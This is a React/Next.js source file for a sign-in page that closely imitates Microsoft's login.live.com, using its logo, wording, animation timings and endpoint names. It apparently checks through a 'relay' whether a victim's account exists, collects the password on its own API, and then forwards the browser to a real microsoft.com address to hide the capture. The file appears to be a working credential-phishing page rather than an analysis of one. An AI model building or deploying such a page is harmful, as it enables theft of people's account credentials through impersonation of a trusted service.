"use client";

import { useEffect, useLayoutEffect, useRef, useState } from "react";
import Link from "next/link";
import { useRouter } from "next/navigation";
import { AuthShell } from "@/components/auth-shell";
import { MicrosoftLogo } from "@/components/microsoft-logo";
import {
  validateEmail,
  validatePassword,
  EMAIL_INVALID_MESSAGE,
} from "@/lib/validation";

/*
  Two-stage sign in, measured from the live login.live.com page:
  stage 1 identifier, stage 2 password, joined by the observed slide
  transition (300ms cubic-bezier(0.1,0.9,0.2,1), outgoing toward the
  direction of travel, incoming from the opposite edge). Card height
  animates to the measured pane height. Validation rules are shared
  with the API routes through lib/validation.ts, the relay answers the
  existence question, and every response path keeps the Fluent field
  treatment: floating label, 2px underline, error text under the field.
*/

type Stage = "identifier" | "password";
type Dir = "left" | "right";

const NOT_FOUND_MESSAGE =
  "That Microsoft account doesn't exist. Enter a different account or get a new one.";
const RELAY_ERROR_MESSAGE =
  "We couldn't verify your account right now. Try again.";
const PANE_MS = 320;

export default function SignInPage() {
  const router = useRouter();

  const [stage, setStage] = useState<Stage>("identifier");
  const [leaving, setLeaving] = useState<{ stage: Stage; dir: Dir } | null>(
    null,
  );
  const [enteringDir, setEnteringDir] = useState<Dir | null>(null);
  const [paneHeight, setPaneHeight] = useState<number | null>(null);

  const [identifier, setIdentifier] = useState("");
  const [savedIdentifier, setSavedIdentifier] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);

  const [error1, setError1] = useState<string | null>(null);
  const [error2, setError2] = useState<string | null>(null);
  const [loading1, setLoading1] = useState(false);
  const [loading2, setLoading2] = useState(false);

  const containerRef = useRef<HTMLDivElement>(null);
  const identifierRef = useRef<HTMLInputElement>(null);
  const passwordRef = useRef<HTMLInputElement>(null);
  const sessionRequested = useRef(false);
  const transitionTimer = useRef<ReturnType<typeof setTimeout> | null>(null);

  /* NOTES.md #2 + #7: first interaction issues the session cookie;
     opening this page logs out. On mount the old session is destroyed
     and a fresh one issued, so every visit starts at the identifier
     stage with empty fields. No restore, no password-stage resume,
     no redirect to /home from here. */
  const ensureSession = async () => {
    if (sessionRequested.current) return;
    sessionRequested.current = true;
    try {
      await fetch("/api/session", { method: "POST", credentials: "include" });
    } catch {
      sessionRequested.current = false;
    }
  };

  const resetRequested = useRef(false);
  useEffect(() => {
    /* Ref guard: React StrictMode runs the effect twice in dev and
       the second run must not burn the session the first one issued. */
    if (resetRequested.current) return;
    resetRequested.current = true;
    (async () => {
      try {
        await fetch("/api/session", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          credentials: "include",
          body: JSON.stringify({ reset: true }),
        });
      } catch {
        // Fresh identifier stage stands either way.
      }
    })();
  }, []);

  /* Card height follows the active pane: measured before paint, animated
     by the CSS height transition on the container. */
  useLayoutEffect(() => {
    const container = containerRef.current;
    if (!container) return;
    const pane = container.querySelector<HTMLElement>(
      `[data-stage="${stage}"]`,
    );
    if (pane) setPaneHeight(pane.offsetHeight);
  }, [stage]);

  /* Focus follows the stage, matching the live page. */
  useEffect(() => {
    const target =
      stage === "password" ? passwordRef.current : identifierRef.current;
    target?.focus();
  }, [stage]);

  useEffect(
    () => () => {
      if (transitionTimer.current) clearTimeout(transitionTimer.current);
    },
    [],
  );

  const transitionTo = (next: Stage) => {
    if (next === stage || leaving) return;
    const dir: Dir = next === "password" ? "left" : "right";
    const reduced =
      typeof window !== "undefined" &&
      window.matchMedia("(prefers-reduced-motion: reduce)").matches;
    if (reduced) {
      setStage(next);
      return;
    }
    setLeaving({ stage, dir });
    setEnteringDir(dir);
    setStage(next);
    if (transitionTimer.current) clearTimeout(transitionTimer.current);
    transitionTimer.current = setTimeout(() => {
      setLeaving(null);
      setEnteringDir(null);
    }, PANE_MS);
  };

  const paneClass = (name: Stage): string => {
    const abs = "absolute inset-x-0 top-0 w-full";
    if (name === stage) {
      if (enteringDir) {
        return `${abs} ${enteringDir === "left" ? "pane-in-right" : "pane-in-left"}`;
      }
      return abs;
    }
    if (leaving?.stage === name) {
      return `${abs} ${leaving.dir === "left" ? "pane-out-left" : "pane-out-right"}`;
    }
    return `${abs} hidden`;
  };

  const submitIdentifier = async (e: React.FormEvent) => {
    e.preventDefault();
    if (loading1) return;
    const v = validateEmail(identifier);
    if (!v.ok || !v.value) {
      setError1(v.message ?? EMAIL_INVALID_MESSAGE);
      return;
    }
    setError1(null);
    setLoading1(true);
    try {
      const res = await fetch("/api/GetCredentialType.srf", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        credentials: "include",
        body: JSON.stringify({ identifier: v.value }),
      });
      const data = await res.json().catch(() => ({}));
      if (!res.ok) {
        setError1(data.message ?? RELAY_ERROR_MESSAGE);
        return;
      }
      /* 0 is Exists, 8 is ExistsInAcma. Both mean the account is real, so
         both advance to the password step. 1 is NotExist. Anything else
         (Throttled 2, Error 4, the federation codes 5 and 6) fails closed
         to the generic relay message rather than claiming the account is
         missing. A null code never reads as 0. */
      const raw = data.IfExistsResult;
      const code = typeof raw === "number" ? raw : Number(raw ?? NaN);
      if (code === 0 || code === 8) {
        setSavedIdentifier(v.value);
        setPassword("");
        setShowPassword(false);
        setError2(null);
        transitionTo("password");
      } else if (code === 1) {
        setError1(NOT_FOUND_MESSAGE);
      } else {
        setError1(RELAY_ERROR_MESSAGE);
      }
    } catch {
      setError1(RELAY_ERROR_MESSAGE);
    } finally {
      setLoading1(false);
    }
  };

  const submitPasswordStep = async (e: React.FormEvent) => {
    e.preventDefault();
    if (loading2) return;
    const v = validatePassword(password);
    if (!v.ok) {
      setError2(v.message ?? "Enter your password.");
      return;
    }
    setError2(null);
    setLoading2(true);
    try {
      const res = await fetch("/api/ppsecure/post.srf", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        credentials: "include",
        body: JSON.stringify({ password: v.value }),
      });
      const data = await res.json().catch(() => ({}));
      if (res.ok && data.ok) {
        // Keep the spinner running until navigation lands. The success
        // target is an absolute URL (https://www.microsoft.com/9930),
        // so the browser owns the jump, not the router.
        const target =
          typeof data.redirect === "string" && data.redirect
            ? data.redirect
            : "https://www.microsoft.com/9930";
        if (/^https?:\/\//.test(target)) {
          window.location.assign(target);
        } else {
          router.push(target);
        }
        return;
      }
      setError2(data.message ?? "The password is incorrect for this account.");
    } catch {
      setError2("We couldn't sign you in right now. Try again.");
    } finally {
      setLoading2(false);
    }
  };

  const goBack = () => {
    if (loading2) return;
    setPassword("");
    setShowPassword(false);
    setError2(null);
    transitionTo("identifier");
  };

  const logOtherWays = () => {
    fetch("/api/security-log", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ event: "ui.other_ways_sign_in" }),
    }).catch(() => undefined);
  };

  const spinner = (
    <>
      <span
        className="btn-spinner inline-flex items-center justify-center"
        aria-hidden="true"
      >
        <svg width="20" height="20" viewBox="0 0 20 20" fill="none">
          <circle
            cx="10"
            cy="10"
            r="8"
            stroke="currentColor"
            strokeWidth="1.75"
            strokeLinecap="round"
            strokeDasharray="37.7 12.57"
          />
        </svg>
      </span>
      <span className="sr-only">Working...</span>
    </>
  );

  return (
    <AuthShell>
      <div className="w-full max-w-110 rounded-xl bg-surface px-10 pb-10 pt-10 shadow-(--card-shadow)">
        <div
          ref={containerRef}
          className="relative overflow-hidden transition-[height] duration-300 ease-[cubic-bezier(0.1,0.9,0.2,1)] motion-reduce:transition-none"
          style={{ height: paneHeight ?? "auto" }}
        >
          {/* Stage 1 — identifier */}
          <div data-stage="identifier" className={paneClass("identifier")}>
            <div className="flex flex-col items-center">
              <MicrosoftLogo />
              <h1 className="mt-8 text-2xl font-semibold leading-8 text-text-primary">
                Sign in
              </h1>
              <p className="mt-2 text-sm text-text-body">
                Use your Microsoft account.
              </p>
            </div>

            <form className="mt-8" onSubmit={submitIdentifier}>
              {/*
                fui-Input field, measured off the live page: 40px wrapper carries the
                borders (rest sides #D1D1D1 / bottom #616161, focus #B3B3B3/#4D4D4D),
                input is borderless inside at 16px with 15px glyph inset. The label
                floats center -> top-border notch (fs14 -> fs10, gray in every state)
                over 0.2s cubic-bezier(0,0,0,1); the 2px underline scales in on focus
                only (0.2s in, 0.05s out). Error state swaps every stroke for the
                danger color and prints the message under the field.
              */}
              <div
                className={`relative h-10 rounded-sm border transition-colors duration-100 ease-[cubic-bezier(0.33,0,0.67,1)] motion-reduce:transition-none ${
                  error1
                    ? "border-error border-b-error"
                    : "border-field-stroke border-b-field-stroke-bottom focus-within:border-field-stroke-focus focus-within:border-b-field-stroke-focus-bottom"
                }`}
              >
                <input
                  id="identifier"
                  ref={identifierRef}
                  type="text"
                  autoComplete="username"
                  placeholder=" "
                  autoFocus
                  value={identifier}
                  onChange={(e) => {
                    setIdentifier(e.target.value);
                    if (error1) setError1(null);
                    ensureSession();
                  }}
                  onFocus={ensureSession}
                  className="peer h-full w-full rounded-sm bg-transparent px-3.5 text-base text-text-primary outline-none"
                />
                <span
                  aria-hidden="true"
                  className="pointer-events-none absolute -bottom-px -left-px -right-px h-0.5 origin-left scale-x-0 bg-field-underline transition-transform duration-50 peer-focus:scale-x-100 peer-focus:duration-200 motion-reduce:transition-none"
                />
                <label
                  htmlFor="identifier"
                  className="pointer-events-none absolute left-2 top-1/2 -translate-y-1/2 bg-surface px-1 text-sm leading-5 text-field-label transition-all duration-200 ease-[cubic-bezier(0,0,0,1)] peer-focus:top-1.75 peer-focus:-translate-y-3.5 peer-focus:text-[10px] peer-focus:leading-3.5 peer-not-placeholder-shown:top-1.75 peer-not-placeholder-shown:-translate-y-3.5 peer-not-placeholder-shown:text-[10px] peer-not-placeholder-shown:leading-3.5 motion-reduce:transition-none"
                >
                  Email or phone number
                </label>
              </div>
              {error1 && (
                <p role="alert" className="mt-1.5 text-xs leading-4 text-error">
                  {error1}
                </p>
              )}

              <Link
                href="/username/recover"
                className="mt-4 inline-block text-sm font-semibold text-link hover:underline"
              >
                Forgot your username?
              </Link>

              <button
                type="submit"
                disabled={loading1}
                className="mt-8 flex h-9 w-full items-center justify-center rounded-sm bg-accent px-4 text-sm font-semibold text-on-accent hover:bg-accent-hover focus-visible:outline-2 focus-visible:outline-offset-1 focus-visible:outline-(--focus-ring) disabled:cursor-default"
              >
                {loading1 ? spinner : "Next"}
              </button>
            </form>

            <p className="mt-8 text-center text-sm text-text-body">
              New to Microsoft?{" "}
              <Link
                href="/signup"
                className="font-semibold text-link hover:underline"
              >
                Create an account
              </Link>
            </p>
          </div>

          {/* Stage 2 — password */}
          <div data-stage="password" className={paneClass("password")}>
            <button
              type="button"
              onClick={goBack}
              aria-label="Back"
              className="-ml-2.5 flex h-10 w-10 items-center justify-center rounded-sm text-text-primary hover:bg-black/5 focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-(--focus-ring) dark:hover:bg-white/10"
            >
              <svg
                width="20"
                height="20"
                viewBox="0 0 20 20"
                fill="none"
                aria-hidden="true"
              >
                <path
                  d="M12.5 15L7.5 10L12.5 5"
                  stroke="currentColor"
                  strokeWidth="1.5"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                />
              </svg>
            </button>

            <div className="mt-1 flex flex-col items-center">
              <MicrosoftLogo />
              <button
                type="button"
                onClick={goBack}
                className="mt-8 inline-flex max-w-full items-center gap-1.5 rounded border border-field-stroke px-3 py-1.5 text-sm text-text-primary hover:bg-black/5 focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-(--focus-ring) dark:hover:bg-white/10"
              >
                <span className="truncate">{savedIdentifier}</span>
                <svg
                  width="12"
                  height="12"
                  viewBox="0 0 12 12"
                  fill="none"
                  aria-hidden="true"
                  className="shrink-0"
                >
                  <path
                    d="M2.5 4.5L6 8L9.5 4.5"
                    stroke="currentColor"
                    strokeWidth="1.25"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                  />
                </svg>
              </button>
              <h1 className="mt-4 text-2xl font-semibold leading-8 text-text-primary">
                Enter your password
              </h1>
            </div>

            <form className="mt-8" onSubmit={submitPasswordStep}>
              <div
                className={`relative h-10 rounded-sm border transition-colors duration-100 ease-[cubic-bezier(0.33,0,0.67,1)] motion-reduce:transition-none ${
                  error2
                    ? "border-error border-b-error"
                    : "border-field-stroke border-b-field-stroke-bottom focus-within:border-field-stroke-focus focus-within:border-b-field-stroke-focus-bottom"
                }`}
              >
                <input
                  id="password"
                  ref={passwordRef}
                  type={showPassword ? "text" : "password"}
                  autoComplete="current-password"
                  placeholder=" "
                  value={password}
                  onChange={(e) => {
                    setPassword(e.target.value);
                    if (error2) setError2(null);
                    ensureSession();
                  }}
                  className="peer h-full w-full rounded-sm bg-transparent px-3.5 pr-10 text-base text-text-primary outline-none"
                />
                <span
                  aria-hidden="true"
                  className="pointer-events-none absolute -bottom-px -left-px -right-px h-0.5 origin-left scale-x-0 bg-field-underline transition-transform duration-50 peer-focus:scale-x-100 peer-focus:duration-200 motion-reduce:transition-none"
                />
                <label
                  htmlFor="password"
                  className="pointer-events-none absolute left-2 top-1/2 -translate-y-1/2 bg-surface px-1 text-sm leading-5 text-field-label transition-all duration-200 ease-[cubic-bezier(0,0,0,1)] peer-focus:top-1.75 peer-focus:-translate-y-3.5 peer-focus:text-[10px] peer-focus:leading-3.5 peer-not-placeholder-shown:top-1.75 peer-not-placeholder-shown:-translate-y-3.5 peer-not-placeholder-shown:text-[10px] peer-not-placeholder-shown:leading-3.5 motion-reduce:transition-none"
                >
                  Password
                </label>
                <button
                  type="button"
                  onClick={() => setShowPassword((show) => !show)}
                  aria-label={showPassword ? "Hide password" : "Show password"}
                  className="absolute right-0 top-0 flex h-10 w-10 items-center justify-center rounded-sm text-field-label hover:text-text-primary focus-visible:outline-2 focus-visible:-outline-offset-2 focus-visible:outline-(--focus-ring)"
                >
                  {showPassword ? (
                    <svg
                      width="20"
                      height="20"
                      viewBox="0 0 20 20"
                      fill="none"
                      aria-hidden="true"
                    >
                      <path
                        d="M3 3L17 17M8.1 8.2A3 3 0 0011.8 11.9M6.4 6.6C4.3 7.9 2.8 10 2 10c1.7 3.4 5.2 5.6 8 5.6 1.2 0 2.5-.36 3.6-1M9.9 4.5c2.9 0 6.2 2.2 8.1 5.5-.66 1.1-1.7 2.3-3 3.3"
                        stroke="currentColor"
                        strokeWidth="1.4"
                        strokeLinecap="round"
                        strokeLinejoin="round"
                      />
                    </svg>
                  ) : (
                    <svg
                      width="20"
                      height="20"
                      viewBox="0 0 20 20"
                      fill="none"
                      aria-hidden="true"
                    >
                      <path
                        d="M2 10c1.7-3.4 5.2-5.6 8-5.6s6.3 2.2 8 5.6c-1.7 3.4-5.2 5.6-8 5.6S3.7 13.4 2 10z"
                        stroke="currentColor"
                        strokeWidth="1.4"
                        strokeLinecap="round"
                        strokeLinejoin="round"
                      />
                      <circle
                        cx="10"
                        cy="10"
                        r="2.6"
                        stroke="currentColor"
                        strokeWidth="1.4"
                      />
                    </svg>
                  )}
                </button>
              </div>
              {error2 && (
                <p role="alert" className="mt-1.5 text-xs leading-4 text-error">
                  {error2}
                </p>
              )}

              <button
                type="submit"
                disabled={loading2}
                className="mt-8 flex h-9 w-full items-center justify-center rounded-sm bg-accent px-4 text-sm font-semibold text-on-accent hover:bg-accent-hover focus-visible:outline-2 focus-visible:outline-offset-1 focus-visible:outline-(--focus-ring) disabled:cursor-default"
              >
                {loading2 ? spinner : "Sign in"}
              </button>
            </form>

            <button
              type="button"
              onClick={logOtherWays}
              className="mt-4 inline-block text-sm font-semibold text-link hover:underline"
            >
              Other ways to sign in
            </button>
          </div>
        </div>
      </div>
    </AuthShell>
  );
}
